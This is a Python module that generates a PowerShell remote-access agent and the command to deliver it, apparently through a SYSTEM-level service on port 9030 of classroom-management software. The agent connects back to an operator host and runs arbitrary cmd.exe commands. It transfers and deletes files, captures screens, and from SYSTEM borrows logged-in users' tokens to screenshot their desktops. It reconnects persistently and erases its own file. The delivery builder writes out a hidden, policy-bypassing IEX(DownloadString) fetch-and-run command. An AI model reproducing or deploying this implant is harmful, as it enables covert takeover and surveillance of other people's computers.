# -*- coding: utf-8 -*-
"""目标端 PowerShell 脚本模板与下发命令构造（脚本一次下发，行协议常驻）。

存活语义（1.29.0 起，两版脚本一致）：

  * **主动断开**（工具箱点「断开」/「关闭目标」）→ 服务端发 BYE，脚本回 BYEOK
    后清掉自己（只有落盘执行才有文件可删；IEX(DownloadString) 是内存执行，
    没有文件痕迹，就只退出）→ 进程结束；
  * **异常断开**（网络中断、目标关机、工具箱被任务管理器结束/闪退）→ 收不到 BYE，
    脚本不退：每 RECONNECT_S 秒重连一次原地址，连上就发 HELLO，等工具箱决定
    恢复还是放弃；工具箱放弃时补发 BYE，脚本才清理退出。

为什么把「重连」放在目标端而不是工具箱：工具箱可能已经不在了（被结束/闪退），
没有任何本地进程能发起恢复；只有目标端知道「上次连的是谁、哪个端口」。
"""
from __future__ import annotations

#: 协议版本：HELLO3 里带着它，客户端据此决定能用哪些命令（老脚本没有，按 1 处理）。
#: 4 = 新增 DRIVES（列可用磁盘根，供文件浏览的「此电脑」虚拟根使用）。
PROTO_VERSION = 4

#: 异常断开后的重连间隔（秒）。放在脚本里而不是命令行：命令行要塞进 9030 单包，
#: 而且这些值现场几乎不会改。
RECONNECT_S = 10


# --------------------------------------------------------------------------
# 目标端 PowerShell 脚本（脚本一次下发，行协议常驻）
# --------------------------------------------------------------------------
AGENT_PS = r"""$ErrorActionPreference = 'SilentlyContinue'
$srv = '%(srv)s'
$port = %(port)d
$ver = '%(ver)s'
$reconnect = %(reconnect)d
$tk = '%(tk)s'
$sid = (Get-Process -Id $PID).SessionId
$hostname = $env:COMPUTERNAME
# 自身路径：只有「落盘执行」（powershell -File x.ps1 / .\x.ps1）才有值；
# IEX((New-Object Net.WebClient).DownloadString(...)) 是内存执行，$null。
$selfPath = $MyInvocation.MyCommand.Path

# 同机同端口只允许一个 Agent 脚本：重复投放时新脚本直接退出。
# 否则两个脚本会互相顶掉对方的连接，日志里只剩「断开 / 连接成功」来回刷屏。
$mutex = $null
try {
    $mutex = New-Object System.Threading.Mutex($false, ('Global\OsEasyAgent_' + $port))
    if (-not $mutex.WaitOne(0, $false)) { exit 0 }
} catch { }

function B64S([string]$s) { [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($s)) }
function B64D([string]$s) { [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s)) }
function Send([string]$line) { $writer.WriteLine($line) }
function SendBlob([string]$tag, [byte[]]$bytes) {
    $b = [Convert]::ToBase64String($bytes)
    Send ($tag + 'B ' + $b.Length)
    $i = 0
    while ($i -lt $b.Length) {
        $n = [Math]::Min(4096, $b.Length - $i)
        Send $b.Substring($i, $n)
        $i += $n
    }
    Send ($tag + 'E')
}

function CleanSelf() {
    # 清理痕迹：只删「自己这个文件」。内存执行没有文件，什么都不做。
    # 先切到 TEMP：脚本目录可能是只读介质，Set-Location 失败也不影响删除。
    if (-not $selfPath) { return }
    try { Set-Location $env:TEMP } catch { }
    try { Remove-Item -LiteralPath $selfPath -Force -ErrorAction Stop } catch { }
}

# 会话 0 的 SYSTEM Agent 没有交互桌面：把截图交给活动用户会话里的 worker（1.46.0）。
# worker 脚本与令牌助手都只在这里定义一次；只有 SHOT 且 sid==0 时才编译/使用。
$shotWorker = @'
$ErrorActionPreference = 'Stop'
try {
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing
    $r = [Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object System.Drawing.Bitmap $r.Width, $r.Height
    $g = [System.Drawing.Graphics]::FromImage($bmp)
    try {
        $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $bmp.Size)
        $ms = New-Object IO.MemoryStream
        try {
            $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
            [IO.File]::WriteAllBytes('__OE_OUT__', $ms.ToArray())
        } finally { $ms.Dispose() }
    } finally { $g.Dispose(); $bmp.Dispose() }
} catch {
    try { [IO.File]::WriteAllText('__OE_OUT__.err', $_.Exception.Message) } catch { }
}
'@

$shotCs = @'
using System;
using System.Runtime.InteropServices;
public static class OeUserShot {
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    struct STARTUPINFO {
        public int cb; public IntPtr lpReserved; public string lpDesktop; public string lpTitle;
        public int dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2; public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }
    [StructLayout(LayoutKind.Sequential)]
    struct PROCESS_INFORMATION { public IntPtr hProcess, hThread; public int dwProcessId, dwThreadId; }
    [StructLayout(LayoutKind.Sequential)]
    struct LUID { public uint LowPart; public int HighPart; }
    [StructLayout(LayoutKind.Sequential)]
    struct LUID_AND_ATTRIBUTES { public LUID Luid; public uint Attributes; }
    [StructLayout(LayoutKind.Sequential)]
    struct TOKEN_PRIVILEGES { public uint PrivilegeCount; public LUID_AND_ATTRIBUTES Privilege; }
    [StructLayout(LayoutKind.Sequential)]
    struct WTS_SESSION_INFO { public int SessionId; public IntPtr pWinStationName; public int State; }

    [DllImport("kernel32.dll")] static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll")] static extern uint WTSGetActiveConsoleSessionId();
    [DllImport("kernel32.dll", SetLastError = true)] static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError = true)] static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("advapi32.dll", SetLastError = true)] static extern bool OpenProcessToken(IntPtr p, uint access, out IntPtr tok);
    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)] static extern bool LookupPrivilegeValue(string sys, string name, out LUID luid);
    [DllImport("advapi32.dll", SetLastError = true)] static extern bool AdjustTokenPrivileges(IntPtr tok, bool disable, ref TOKEN_PRIVILEGES tp, uint len, IntPtr prev, IntPtr ret);
    [DllImport("advapi32.dll", SetLastError = true)] static extern bool DuplicateTokenEx(IntPtr tok, uint access, IntPtr attrs, int imp, int type, out IntPtr newTok);
    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)] static extern bool CreateProcessAsUserW(IntPtr tok, string app, string cmd, IntPtr pa, IntPtr ta, bool inherit, uint flags, IntPtr env, string cwd, ref STARTUPINFO si, out PROCESS_INFORMATION pi);
    [DllImport("wtsapi32.dll", SetLastError = true)] static extern bool WTSQueryUserToken(int sessionId, out IntPtr tok);
    [DllImport("wtsapi32.dll", SetLastError = true)] static extern bool WTSEnumerateSessionsW(IntPtr srv, int reserved, int ver, out IntPtr pInfo, out int count);
    [DllImport("wtsapi32.dll", SetLastError = true)] static extern void WTSFreeMemory(IntPtr p);

    public static string LastError = "";

    static void EnablePrivilege(string name) {
        IntPtr tok;
        if (!OpenProcessToken(GetCurrentProcess(), 0x28, out tok)) return;
        try {
            LUID luid;
            if (LookupPrivilegeValue(null, name, out luid)) {
                TOKEN_PRIVILEGES tp = new TOKEN_PRIVILEGES();
                tp.PrivilegeCount = 1;
                tp.Privilege.Luid = luid;
                tp.Privilege.Attributes = 2;
                AdjustTokenPrivileges(tok, false, ref tp, (uint)Marshal.SizeOf(typeof(TOKEN_PRIVILEGES)), IntPtr.Zero, IntPtr.Zero);
            }
        } finally { CloseHandle(tok); }
    }

    static bool TrySession(int id) {
        IntPtr tok;
        if (WTSQueryUserToken(id, out tok)) {
            CloseHandle(tok);
            return true;
        }
        return false;
    }

    public static int FindSession() {
        EnablePrivilege("SeTcbPrivilege");
        EnablePrivilege("SeAssignPrimaryTokenPrivilege");
        EnablePrivilege("SeIncreaseQuotaPrivilege");
        int console = (int)WTSGetActiveConsoleSessionId();
        int first = -1;
        if (console > 0 && TrySession(console)) return console;
        IntPtr pInfo;
        int count;
        try {
            if (WTSEnumerateSessionsW(IntPtr.Zero, 0, 1, out pInfo, out count)) {
                try {
                    int size = Marshal.SizeOf(typeof(WTS_SESSION_INFO));
                    for (int i = 0; i < count; i++) {
                        WTS_SESSION_INFO item = (WTS_SESSION_INFO)Marshal.PtrToStructure(new IntPtr(pInfo.ToInt64() + i * size), typeof(WTS_SESSION_INFO));
                        if (item.State == 0 && item.SessionId > 0 && item.SessionId != console) {
                            if (first < 0 && TrySession(item.SessionId)) first = item.SessionId;
                        }
                    }
                } finally { WTSFreeMemory(pInfo); }
            }
        } catch { }
        if (first >= 0) return first;
        LastError = "没有找到可用的用户会话（需要用户已登录桌面）";
        return -1;
    }

    public static IntPtr Launch(int session, string cmdLine) {
        LastError = "";
        IntPtr tok;
        if (!WTSQueryUserToken(session, out tok)) {
            LastError = "WTSQueryUserToken 失败(" + Marshal.GetLastWin32Error() + ")";
            return IntPtr.Zero;
        }
        try {
            IntPtr primary;
            if (!DuplicateTokenEx(tok, 0x02000000, IntPtr.Zero, 2, 1, out primary)) {
                LastError = "DuplicateTokenEx 失败(" + Marshal.GetLastWin32Error() + ")";
                return IntPtr.Zero;
            }
            try {
                STARTUPINFO si = new STARTUPINFO();
                si.cb = Marshal.SizeOf(typeof(STARTUPINFO));
                si.lpDesktop = "winsta0\\default";
                si.dwFlags = 1;
                si.wShowWindow = 0;
                PROCESS_INFORMATION pi;
                if (!CreateProcessAsUserW(primary, null, cmdLine, IntPtr.Zero, IntPtr.Zero, false, 0x08000000, IntPtr.Zero, null, ref si, out pi)) {
                    LastError = "CreateProcessAsUserW 失败(" + Marshal.GetLastWin32Error() + ")";
                    return IntPtr.Zero;
                }
                CloseHandle(pi.hThread);
                return pi.hProcess;
            } finally { CloseHandle(primary); }
        } finally { CloseHandle(tok); }
    }

    public static bool Wait(IntPtr h, int ms) {
        return WaitForSingleObject(h, (uint)ms) == 0;
    }
    public static void Close(IntPtr h) { if (h != IntPtr.Zero) CloseHandle(h); }
}
'@

function Get-UserSessionShot {
    if (-not ('OeUserShot' -as [type])) {
        Add-Type -TypeDefinition $shotCs -ErrorAction Stop
    }
    $sess = [OeUserShot]::FindSession()
    if ($sess -lt 0) { throw ([OeUserShot]::LastError) }
    $tmpDir = Join-Path $env:SystemRoot 'Temp'
    if (-not (Test-Path -LiteralPath $tmpDir)) { $tmpDir = $env:TEMP }
    $tag = [guid]::NewGuid().ToString('N').Substring(0, 10)
    $out = Join-Path $tmpDir ('oe_shot_' + $PID + '_' + $tag + '.png')
    $worker = $shotWorker.Replace('__OE_OUT__', $out)
    $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($worker))
    $psExe = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    $cmd = '"' + $psExe + '" -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand ' + $enc
    $h = [OeUserShot]::Launch($sess, $cmd)
    if ($h -eq [IntPtr]::Zero) { throw ([OeUserShot]::LastError) }
    $finished = $false
    try { $finished = [OeUserShot]::Wait($h, 20000) } finally { [OeUserShot]::Close($h) }
    $errFile = $out + '.err'
    try {
        if (-not $finished) { throw '用户会话截图进程超时（20 秒）' }
        if (Test-Path -LiteralPath $out) {
            $bytes = [IO.File]::ReadAllBytes($out)
            if ($bytes.Length -gt 8) { return $bytes }
        }
        $msg = ''
        if (Test-Path -LiteralPath $errFile) { try { $msg = [IO.File]::ReadAllText($errFile) } catch { } }
        $text = '用户会话截图失败'
        if ($msg) { $text = $text + '：' + $msg }
        throw $text
    } finally {
        Remove-Item -LiteralPath $out -Force -ErrorAction SilentlyContinue
        Remove-Item -LiteralPath $errFile -Force -ErrorAction SilentlyContinue
    }
}

while ($true) {
    # ---- 连接（首次投放 / 异常断开后的重连都走这里）----
    $client = New-Object Net.Sockets.TcpClient
    $linked = $false
    try { $client.Connect($srv, $port); $linked = $true } catch { $linked = $false }
    if (-not $linked) {
        # 连不上（目标机还连不到工具箱）：保活等待，绝不退出
        Start-Sleep -Seconds $reconnect
        continue
    }
    $stream = $client.GetStream()
    $reader = New-Object IO.StreamReader($stream, [Text.Encoding]::ASCII)
    $writer = New-Object IO.StreamWriter($stream, [Text.Encoding]::ASCII)
    $writer.AutoFlush = $true
    # 开 TCP keepalive：母机断电/拔网线不发 FIN，不开的话 ReadLine 永远阻塞，
    # 脚本既不退出也不重连（Windows 默认 2 小时才探一次）。
    try {
        $client.Client.SetSocketOption([Net.Sockets.SocketOptionLevel]::Socket,
            [Net.Sockets.SocketOptionName]::KeepAlive, $true)
        $client.Client.IOControl([Net.Sockets.IOControlCode]::KeepAliveValues,
            ([BitConverter]::GetBytes([int]1) + [BitConverter]::GetBytes([int]10000) +
             [BitConverter]::GetBytes([int]3000)), $null)
    } catch { }
    if ($tk) {
        Send ('HELLO4 ' + (B64S ($ver + '|' + (whoami) + '|' + $sid + '|' + $hostname + '|' + $tk)))
    } else {
        Send ('HELLO3 ' + (B64S ($ver + '|' + (whoami) + '|' + $sid + '|' + $hostname)))
    }
    $bye = $false

    while ($true) {
        # 断线有两种：对端发 FIN（ReadLine 返回 $null）和静默消失（抛 IOException）。
        # 后者以前会把整个脚本带走、再也不重连 —— 必须一起按「断线」处理。
        $line = $null
        try { $line = $reader.ReadLine() } catch { $line = $null }
        if ($line -eq $null) { break }        # 连接断了：交给外层判断是恢复还是退出
        if ($line.Trim() -eq '') { continue }
        $sp = $line.Split(' ')
        $c = $sp[0]
        if ($c -eq 'PING') {
            Send ('PONG ' + (Get-Date -Format 'o'))
        } elseif ($c -eq 'VER') {
            Send ('VER ' + (B64S $ver))
        } elseif ($c -eq 'INFO') {
            $os = (Get-CimInstance Win32_OperatingSystem).Caption
            Send ('INFO ' + (B64S ((whoami) + '|' + $sid + '|' + $hostname + '|' + $os)))
        } elseif ($c -eq 'PWD') {
            Send ('PWD ' + (B64S ((Get-Location).Path)))
        } elseif ($c -eq 'DRIVES') {
            # 可用磁盘根（如 C:\、D:\）：只列就绪的盘，空光驱/断开的网络盘不返回
            try {
                $roots = @()
                foreach ($d in [IO.DriveInfo]::GetDrives()) {
                    if ($d.IsReady) { $roots += $d.Name }
                }
                Send ('DRIVES ' + (B64S ($roots -join '|')))
            } catch {
                Send 'ERR ' + (B64S ('drives failed: ' + $_.Exception.Message))
            }
        } elseif ($c -eq 'STAT') {
            $path = B64D($sp[1])
            try {
                if (Test-Path -LiteralPath $path) {
                    $it = Get-Item -LiteralPath $path -Force
                    $t = 'F'; if ($it.PSIsContainer) { $t = 'D' }
                    $ticks = 0
                    try { $ticks = $it.LastWriteTimeUtc.Ticks } catch { }
                    $len = 0
                    try { $len = $it.Length } catch { }
                    if ($len -eq $null) { $len = 0 }
                    Send ('STAT ' + (B64S ($it.FullName)) + '|' + $len + '|' + $ticks + '|' + $t)
                } else {
                    Send 'ERR ' + (B64S ('not found: ' + $path))
                }
            } catch {
                Send 'ERR ' + (B64S $_.Exception.Message)
            }
        } elseif ($c -eq 'LS') {
            $path = B64D($sp[1])
            if (-not (Test-Path -LiteralPath $path)) {
                Send 'ERR ' + (B64S ('not found: ' + $path))
            } else {
                $items = @(Get-ChildItem -LiteralPath $path -Force -ErrorAction SilentlyContinue)
                Send ('LSB ' + $items.Count)
                foreach ($it in $items) {
                    $t = 'F'; if ($it.PSIsContainer) { $t = 'D' }
                    $ticks = 0
                    try { $ticks = $it.LastWriteTimeUtc.Ticks } catch { }
                    $len = 0
                    try { $len = $it.Length } catch { }
                    if ($len -eq $null) { $len = 0 }
                    Send ('E ' + (B64S ($it.Name)) + '|' + $len + '|' + $ticks + '|' + $t)
                }
                Send 'LSE'
            }
        } elseif ($c -eq 'GETB') {
            $path = B64D($sp[1]); $off = [int64]$sp[2]; $len = [int]$sp[3]
            try {
                $fs = [IO.File]::Open($path, 'Open', 'Read', 'ReadWrite')
                $fs.Seek($off, 'Begin') | Out-Null
                $buf = New-Object byte[] $len
                $n = $fs.Read($buf, 0, $len)
                $fs.Close()
                $out = New-Object byte[] $n
                [Array]::Copy($buf, $out, $n)
                SendBlob 'DB' $out
            } catch {
                Send 'ERR ' + (B64S ($_.Exception.Message))
            }
        } elseif ($c -eq 'PUTB') {
            $path = B64D($sp[1]); $total = [int64]$sp[2]
            try {
                # 父目录不存在就建：Python 版一直这么做，PS 版以前直接 File::Create 失败
                $parent = [IO.Path]::GetDirectoryName($path)
                if ($parent -and -not (Test-Path -LiteralPath $parent)) {
                    New-Item -ItemType Directory -Path $parent -Force | Out-Null
                }
                $fs = [IO.File]::Create($path)
                Send 'READY'
                $got = 0
                $bad = $false
                while ($true) {
                    $l = $reader.ReadLine()
                    if ($l -eq 'DONE' -or $l -eq $null) { break }
                    try {
                        $buf = [Convert]::FromBase64String($l)
                        $fs.Write($buf, 0, $buf.Length)
                        $got += $buf.Length
                    } catch { $bad = $true; break }
                }
                $fs.Close()
                if ($bad) {
                    # 半截文件不能留在目标机：删掉再报错（1.29.0，之前会留个残文件）
                    try { Remove-Item -LiteralPath $path -Force -ErrorAction Stop } catch { }
                    Send 'ERR ' + (B64S ('上传分片损坏，已删除半成品: ' + $path))
                } else {
                    Send ('PUTOK ' + $got)
                }
            } catch {
                Send 'ERR ' + (B64S ($_.Exception.Message))
            }
        } elseif ($c -eq 'ELEV') {
            # 身份与提权判定：只读，不改任何系统状态。
            # 回 ELEV <b64>(身份|管理员|SYSTEM|构建.UBR)，构建号取注册表 CurrentBuildNumber+UBR
            # （platform.version() 通常没有 UBR，缺它就无法和修复基线比较）。
            try {
                $id = (whoami)
                $admin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
                $sys = '0'; if ($id -match '(?i)system$') { $sys = '1' }
                $a = '0'; if ($admin) { $a = '1' }
                $cv = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
                $build = "$($cv.CurrentBuildNumber).$($cv.UBR)"
                Send ('ELEV ' + (B64S ($id + '|' + $a + '|' + $sys + '|' + $build)))
            } catch {
                $m = $_.Exception.Message
                if (-not $m) { $m = $_.Exception.GetType().FullName }
                Send 'ERR ' + (B64S ('elev failed: ' + $m))
            }
        } elseif ($c -eq 'SHOT') {
            # 三种失败要说清：会话 0（已改走用户会话截图）、缺依赖、桌面被锁。
            try {
                if ("$sid" -eq '0') {
                    SendBlob 'SHOT' (Get-UserSessionShot)
                } else {
                    try {
                        Add-Type -AssemblyName System.Windows.Forms -ErrorAction Stop
                        Add-Type -AssemblyName System.Drawing -ErrorAction Stop
                    } catch {
                        throw '目标机缺 System.Windows.Forms / System.Drawing（PowerShell 7 常见）：改用 powershell.exe，或安装 Windows Desktop Runtime'
                    }
                    $r = [Windows.Forms.SystemInformation]::VirtualScreen
                    $bmp = New-Object System.Drawing.Bitmap $r.Width, $r.Height
                    $g = [System.Drawing.Graphics]::FromImage($bmp)
                    $ms = $null
                    try {
                        $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $bmp.Size)
                        $ms = New-Object IO.MemoryStream
                        $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
                        SendBlob 'SHOT' $ms.ToArray()
                    } finally {
                        if ($ms) { $ms.Dispose() }
                        if ($g) { $g.Dispose() }
                        if ($bmp) { $bmp.Dispose() }
                    }
                }
            } catch {
                $m = $_.Exception.Message
                if (-not $m) { $m = $_.Exception.GetType().FullName }
                Send 'ERR ' + (B64S ('shot failed: ' + $m))
            }
        } elseif ($c -eq 'EXEC') {
            # 注意：PS 版 EXEC 没有目标端超时（cmd.exe 输出经 Out-String 会一直等），
            # Python 版有 120 s 超时。这条差异是现场验证过的，不要顺手改：
            # 客户端已改成「代理正忙时跳过心跳」，长命令不会再被误判掉线（见 client.py）。
            $cmd = B64D($sp[1])
            try {
                $out = (& cmd.exe /c $cmd 2>&1 | Out-String)
            } catch {
                $out = $_.Exception.Message
            }
            SendBlob 'XB' ([Text.Encoding]::UTF8.GetBytes($out))
        } elseif ($c -eq 'MKDIR') {
            # 删除/移动/复制的旧实现一律没写 -ErrorAction Stop：PowerShell 默认 ErrorAction=Continue，
            # 单个文件被占用/无权限只是往错误流打一行就继续，循环体里没有任何东西把它变成异常，
            # 于是照样 Send 'OK' —— 界面上就是「点了删除，什么都没发生，也没有任何提示」。
            # 现在两份都做：一是 -ErrorAction Stop 让部分失败直接抛；二是事后 Test-Path 复核终态。
            $p = B64D($sp[1])
            try {
                New-Item -ItemType Directory -Path $p -Force -ErrorAction Stop | Out-Null
                if (-not (Test-Path -LiteralPath $p)) {
                    Send 'ERR ' + (B64S ('创建后目录不存在: ' + $p))
                } else { Send 'OK' }
            } catch { Send 'ERR ' + (B64S ('新建目录失败: ' + $_.Exception.Message)) }
        } elseif ($c -eq 'RM') {
            $p = B64D($sp[1])
            try {
                Remove-Item -LiteralPath $p -Recurse -Force -ErrorAction Stop
                if (Test-Path -LiteralPath $p) {
                    Send 'ERR ' + (B64S ('删除未完成，路径仍存在（被占用或无权限）: ' + $p))
                } else { Send 'OK' }
            } catch { Send 'ERR ' + (B64S ('删除失败: ' + $_.Exception.Message)) }
        } elseif ($c -eq 'REN') {
            $s = B64D($sp[1]); $d = B64D($sp[2])
            try {
                Move-Item -LiteralPath $s -Destination $d -Force -ErrorAction Stop
                if (-not (Test-Path -LiteralPath $d)) {
                    Send 'ERR ' + (B64S ('移动后目标不存在: ' + $d))
                } else { Send 'OK' }
            } catch { Send 'ERR ' + (B64S ('改名/移动失败: ' + $_.Exception.Message)) }
        } elseif ($c -eq 'CP') {
            $s = B64D($sp[1]); $d = B64D($sp[2])
            try {
                Copy-Item -LiteralPath $s -Destination $d -Recurse -Force -ErrorAction Stop
                if (-not (Test-Path -LiteralPath $d)) {
                    Send 'ERR ' + (B64S ('复制后目标不存在: ' + $d))
                } else { Send 'OK' }
            } catch { Send 'ERR ' + (B64S ('复制失败: ' + $_.Exception.Message)) }
        } elseif ($c -eq 'BYE') {
            $bye = $true
            Send 'BYEOK'
            break
        }
    }

    try { $client.Close() } catch { }
    if ($bye) {
        # 主动断开：清理痕迹后退出。内存执行时 CleanSelf 什么都不做。
        CleanSelf
        exit 0
    }
    # 异常断开（网络/关机/工具箱异常退出）：保活，等工具箱回来
    Start-Sleep -Seconds $reconnect
}
"""


def build_agent_script(srv, port, reconnect=RECONNECT_S, version=PROTO_VERSION,
                       token=""):
    """生成目标端脚本：$srv 为回连地址，$port 为反连端口。"""
    return (AGENT_PS % {"srv": srv, "port": int(port), "ver": str(version),
                        "reconnect": int(reconnect),
                        "tk": str(token or "")}).encode("utf-8")


def build_agent_cmd3(http_host, http_port, path="/agent.ps1"):
    """构造下发命令（cmd3 字段）：从本机 HTTP 拉脚本并就地执行。

    IEX(DownloadString) 是内存执行，目标机不留 .ps1 文件；所以「主动断开后的自清理」
    在这种链路上没有文件可删，脚本里的 CleanSelf 会直接跳过。

    两点现场加固（1.45.3）：

      1. 用 Windows PowerShell 的绝对路径。kill3.bat 由 9030 服务以 SYSTEM 执行，它的
         PATH 可能不含 WindowsPowerShell —— 与 1.12.4 修过的「Python 模式在 SYSTEM 下
         找不到解释器」同一类问题；裸 `powershell` 在那种机器上永远起不来，表现为
         「投放成功、永远等不到回连」。
      2. 下载器显式清代理 + 按 UTF-8 解码：WebClient 默认走系统代理、按系统 ANSI 解码
         响应，而脚本是 UTF-8（含中文）——不指定编码时中文会乱码，系统代理也会让请求
         根本到不了本机（probe 脚本早就显式清过代理）。
    """
    url = "http://%s:%d%s" % (http_host, int(http_port), path)
    ps = "%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    code = ("$w=New-Object Net.WebClient;$w.Proxy=$null;"
            "$w.Encoding=[Text.Encoding]::UTF8;IEX($w.DownloadString('%s'))" % url)
    return ("%s -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass "
            "-Command \"%s\"" % (ps, code))
